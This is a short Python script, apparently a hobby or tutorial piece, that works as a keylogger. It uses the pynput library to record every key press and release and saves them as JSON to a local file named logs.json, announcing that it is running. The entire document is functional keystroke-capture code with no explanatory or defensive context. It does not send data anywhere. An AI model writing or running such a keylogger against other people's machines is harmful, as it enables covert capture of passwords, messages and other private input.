from pynput import keyboard
import json

keyList = []
x = False

def updateJsonFile(keyList):
    with open('logs.json', 'w') as keyStrokes:
        json.dump(keyList, keyStrokes, indent = 2)

def on_press(key):
    global x, keyList
    if not x:
        keyList.append( {'pressed' : f'{key}'} )
        x = True
    updateJsonFile(keyList)

def on_release(key):
    global x, keyList
    keyList.append({'Released' : f'{key}'})
    x = False
    updateJsonFile(keyList)

print("[+] Running keylogger successfully! \n saving the key logs in 'logs.json'")

with keyboard.Listener(
    on_press = on_press,
    on_release = on_release) as Listener:
    Listener.join()
    
